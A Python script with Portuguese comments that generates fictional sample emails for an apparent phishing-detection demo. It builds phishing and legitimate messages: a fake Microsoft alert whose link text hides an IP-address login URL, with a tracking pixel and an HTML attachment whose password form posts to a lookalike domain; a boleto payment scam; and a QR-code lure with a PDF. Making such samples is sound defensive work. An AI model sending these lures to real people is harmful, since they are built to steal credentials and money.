#!/usr/bin/env python3
"""Gera os e-mails de exemplo (fictícios) em amostras/ e o arquivo web/js/amostras.js.

Requer: pip install qrcode reportlab
Uso: python3 scripts/gerar-amostras.py
"""
import base64, io, json, os, quopri

import qrcode
from reportlab.lib.pagesizes import A4
from reportlab.pdfgen import canvas

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OUT = os.path.join(ROOT, 'amostras')
os.makedirs(OUT, exist_ok=True)


def crlf(s):
    return s.replace('\r\n', '\n').replace('\n', '\r\n').encode('utf-8')


def b64(data):
    if isinstance(data, str):
        data = data.encode('utf-8')
    return base64.encodebytes(data).decode()


def ew(s):
    return '=?UTF-8?B?' + base64.b64encode(s.encode()).decode() + '?='


def qr_png(text, box=8):
    img = qrcode.make(text, box_size=box, border=4)
    buf = io.BytesIO()
    img.save(buf, format='PNG')
    return buf.getvalue()


# ---------------------------------------------------------------- 01 phishing clássico
html1 = """<html><body style="font-family:Segoe UI">
<p>Prezado(a) usuário(a),</p>
<p>Detectamos atividade suspeita na sua conta. Sua conta será bloqueada em 24 horas se você não confirmar seus dados.</p>
<p><a href="http://185.193.12.7/office/login.php?u=colaborador">https://account.microsoft.com/security</a></p>
<p>Para sua segurança, verifique sua conta imediatamente.</p>
<p>Equipe de Segurança Microsoft</p>
<img src="https://tracker.example-evil.top/p.gif" width="1" height="1">
</body></html>"""
text1 = "Detectamos atividade suspeita. Acesse https://account.microsoft.com/security para verificar sua conta."
attach_html = "<html><body><form action='https://coleta.micros0ft-suporte.com/post.php' method='post'><input type='password' name='p'></form></body></html>"
eml1 = f"""Return-Path: <bounce@mailer-xyz.ru>
Received: from mx-in.empresa.com.br (mx-in.empresa.com.br [10.20.0.15])
\tby mbx01.empresa.com.br with ESMTPS id 7c1d; Wed, 9 Dec 2026 08:14:09 -0300
Received: from mail.micros0ft-suporte.com (unknown [185.193.12.7])
\tby mx-in.empresa.com.br with ESMTP id 4f9a; Wed, 9 Dec 2026 08:14:02 -0300
Received: from [10.0.0.5] (helo=desktop-k2)
\tby mail.micros0ft-suporte.com with ESMTPA; Wed, 9 Dec 2026 11:58:40 -0300
Authentication-Results: mx-in.empresa.com.br;
\tspf=fail (sender IP is 185.193.12.7) smtp.mailfrom=micros0ft-suporte.com;
\tdkim=none;
\tdmarc=fail action=quarantine header.from=micros0ft-suporte.com
From: {ew('Suporte Microsoft')} <no-reply@micros0ft-suporte.com>
Reply-To: cobranca.fatura@gmail.com
To: colaborador@empresa.com.br
Subject: {ew('Aviso: sua conta será bloqueada em 24 horas')}
Date: Wed, 9 Dec 2026 08:13:55 -0300
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="==MIX=="

--==MIX==
Content-Type: multipart/alternative; boundary="==ALT=="

--==ALT==
Content-Type: text/plain; charset=utf-8
Content-Transfer-Encoding: quoted-printable

{quopri.encodestring(text1.encode()).decode()}
--==ALT==
Content-Type: text/html; charset=utf-8
Content-Transfer-Encoding: base64

{b64(html1)}--==ALT==--

--==MIX==
Content-Type: text/html; name="Fatura_Dezembro.pdf.html"
Content-Disposition: attachment; filename="Fatura_Dezembro.pdf.html"
Content-Transfer-Encoding: base64

{b64(attach_html)}--==MIX==--
"""
open(os.path.join(OUT, '01-phishing-microsoft.eml'), 'wb').write(crlf(eml1))

# ---------------------------------------------------------------- 02 boleto suspeito
text2 = """Olá,

Segue o boleto referente à nota fiscal 4471 em aberto. Pedimos o pagamento até amanhã para evitar protesto.

Boleto: https://bit.ly/3xBoleto4471

Qualquer dúvida responda este e-mail.

Financeiro
"""
eml2 = f"""Return-Path: <financeiro.cobrancas2026@gmail.com>
Received: from mail-sor-f41.google.com (mail-sor-f41.google.com [209.85.220.41])
        by mx-in.empresa.com.br with ESMTPS id 9a2b; Tue, 8 Dec 2026 16:02:15 -0300
Received: by mail-sor-f41.google.com with SMTP id a1b2c3; Tue, 08 Dec 2026 11:02:11 -0800 (PST)
Authentication-Results: mx-in.empresa.com.br;
       spf=pass smtp.mailfrom=gmail.com;
       dkim=pass header.d=gmail.com;
       dmarc=pass header.from=gmail.com
From: Financeiro Fornecedor <financeiro.cobrancas2026@gmail.com>
Reply-To: pagamentos@fornecedor-boletos.com
To: compras@empresa.com.br
Subject: Boleto em aberto - NF 4471
Date: Tue, 8 Dec 2026 16:02:11 -0300
Message-ID: <CAF8x1@mail.gmail.com>
MIME-Version: 1.0
Content-Type: text/plain; charset="iso-8859-1"
Content-Transfer-Encoding: quoted-printable

{quopri.encodestring(text2.encode('latin-1')).decode()}"""
open(os.path.join(OUT, '02-suspeito-boleto.eml'), 'wb').write(eml2.replace('\n', '\r\n').encode('latin-1'))

# ---------------------------------------------------------------- 03 legítimo
text3 = """Oi, pessoal,

A reunião de planejamento do primeiro trimestre ficou para quinta, às 10h, na sala 3.
A pauta está em https://intranet.empresa.com.br/agenda/q1

Abraço,
Marina
"""
eml3 = f"""Return-Path: <marina.costa@empresa.com.br>
Received: from mbx02.empresa.com.br (10.20.0.22) by mbx01.empresa.com.br with ESMTPS; Mon, 7 Dec 2026 09:30:02 -0300
Received: from NB-MARINA (10.30.4.17) by mbx02.empresa.com.br with ESMTPSA; Mon, 7 Dec 2026 09:30:01 -0300
Authentication-Results: mx-in.empresa.com.br;
       spf=pass smtp.mailfrom=empresa.com.br;
       dkim=pass header.d=empresa.com.br;
       dmarc=pass header.from=empresa.com.br
From: Marina Costa <marina.costa@empresa.com.br>
To: equipe-ti@empresa.com.br
Subject: =?UTF-8?Q?Reuni=C3=A3o_de_planejamento_Q1?=
Date: Mon, 7 Dec 2026 09:30:00 -0300
Message-ID: <20261207093000.1234@empresa.com.br>
MIME-Version: 1.0
Content-Type: text/plain; charset=utf-8
Content-Transfer-Encoding: 8bit

{text3}"""
open(os.path.join(OUT, '03-seguro-reuniao.eml'), 'wb').write(crlf(eml3))

# ---------------------------------------------------------------- 04 relato com anexo
inner = open(os.path.join(OUT, '01-phishing-microsoft.eml'), 'rb').read().decode('utf-8')
eml4 = f"""Return-Path: <joao.silva@empresa.com.br>
Received: from NB-JOAO (10.30.4.40) by mbx01.empresa.com.br with ESMTPSA; Wed, 9 Dec 2026 08:40:13 -0300
Authentication-Results: mx-in.empresa.com.br; spf=pass smtp.mailfrom=empresa.com.br; dkim=pass header.d=empresa.com.br; dmarc=pass header.from=empresa.com.br
From: Joao Silva <joao.silva@empresa.com.br>
To: seguranca@empresa.com.br
Subject: =?UTF-8?Q?[Reportado]_Aviso=3A_sua_conta_ser=C3=A1_bloqueada?=
Date: Wed, 9 Dec 2026 08:40:12 -0300
Message-ID: <relato-8812@empresa.com.br>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="REL"

--REL
Content-Type: text/plain; charset=utf-8

Recebi esse e-mail estranho, podem verificar? Não cliquei em nada.

--REL
Content-Type: message/rfc822; name="e-mail-suspeito.eml"
Content-Disposition: attachment; filename="e-mail-suspeito.eml"

{inner}
--REL--
"""
open(os.path.join(OUT, '04-relato-com-anexo.eml'), 'wb').write(crlf(eml4))

# ---------------------------------------------------------------- 05 quishing
qr_inline = qr_png('https://beneficios-colaborador.web.app/vale/login?id=88412', box=7)

pdf_buf = io.BytesIO()
c = canvas.Canvas(pdf_buf, pagesize=A4)
w, h = A4
c.setFont('Helvetica-Bold', 18)
c.drawString(60, h - 90, 'Comunicado RH - Atualizacao de beneficios 2027')
c.setFont('Helvetica', 12)
c.drawString(60, h - 120, 'Escaneie o QR code com o celular para manter seu vale-refeicao ativo.')
c.drawString(60, h - 138, 'Prazo: sexta-feira. Apos essa data o beneficio sera suspenso.')
qr_pdf = qr_png('https://rh-portal-beneficios.xyz/atualizar?c=88412', box=6)
from reportlab.lib.utils import ImageReader
c.drawImage(ImageReader(io.BytesIO(qr_pdf)), 60, h - 420, width=240, height=240)
c.drawString(60, h - 450, 'Ou acesse: portal de beneficios')
c.linkURL('http://bit.ly/rh-beneficios-2027', (60, h - 455, 260, h - 440), relative=0)
c.showPage()
c.save()
pdf_bytes = pdf_buf.getvalue()

html5 = """<html><body style="font-family:Arial">
<p>Olá, colaborador(a)!</p>
<p>O RH está atualizando o cadastro de benefícios. Escaneie o QR code abaixo com o celular e confirme seus dados até sexta-feira para não perder o vale-refeição.</p>
<p><img src="cid:qr-beneficios" width="210" height="210" alt="QR code"></p>
<p>O comunicado completo está em anexo.</p>
<p>Recursos Humanos</p>
</body></html>"""
eml5 = f"""Return-Path: <envio@mkt-rh-portal.xyz>
Received: from smtp.mkt-rh-portal.xyz (smtp.mkt-rh-portal.xyz [45.141.84.120])
\tby mx-in.empresa.com.br with ESMTP id 31fe; Thu, 10 Dec 2026 07:51:20 -0300
Authentication-Results: mx-in.empresa.com.br;
\tspf=pass smtp.mailfrom=mkt-rh-portal.xyz;
\tdkim=none;
\tdmarc=none header.from=beneficios-colaborador.com
From: {ew('RH - Benefícios')} <rh@beneficios-colaborador.com>
To: colaborador@empresa.com.br
Subject: {ew('Atualize seu vale-refeição até sexta')}
Date: Thu, 10 Dec 2026 07:51:12 -0300
Message-ID: <a81f2@mkt-rh-portal.xyz>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="MX5"

--MX5
Content-Type: multipart/related; boundary="REL5"

--REL5
Content-Type: text/html; charset=utf-8
Content-Transfer-Encoding: base64

{b64(html5)}--REL5
Content-Type: image/png
Content-ID: <qr-beneficios>
Content-Disposition: inline
Content-Transfer-Encoding: base64

{b64(qr_inline)}--REL5--

--MX5
Content-Type: application/pdf; name="Comunicado_RH.pdf"
Content-Disposition: attachment; filename="Comunicado_RH.pdf"
Content-Transfer-Encoding: base64

{b64(pdf_bytes)}--MX5--
"""
open(os.path.join(OUT, '05-quishing-rh.eml'), 'wb').write(crlf(eml5))

# ---------------------------------------------------------------- amostras.js
labels = [
    ('01-phishing-microsoft.eml', 'Phishing'),
    ('02-suspeito-boleto.eml', 'Boleto suspeito'),
    ('03-seguro-reuniao.eml', 'Reunião legítima'),
    ('04-relato-com-anexo.eml', 'Relato com anexo'),
    ('05-quishing-rh.eml', 'QR code (quishing)'),
]
items = [{'file': f, 'label': l, 'b64': base64.b64encode(open(os.path.join(OUT, f), 'rb').read()).decode()} for f, l in labels]
js = ("/* Farol — e-mails de exemplo (fictícios) para demonstração. Gerado por scripts/gerar-amostras.py */\n"
      "(function (g) {\n  'use strict';\n  g.FarolAmostras = " + json.dumps(items, ensure_ascii=False, indent=2) +
      ";\n})(typeof window !== 'undefined' ? window : globalThis);\n")
open(os.path.join(ROOT, 'web', 'js', 'amostras.js'), 'w').write(js)
print('ok:', ', '.join(f for f, _ in labels))
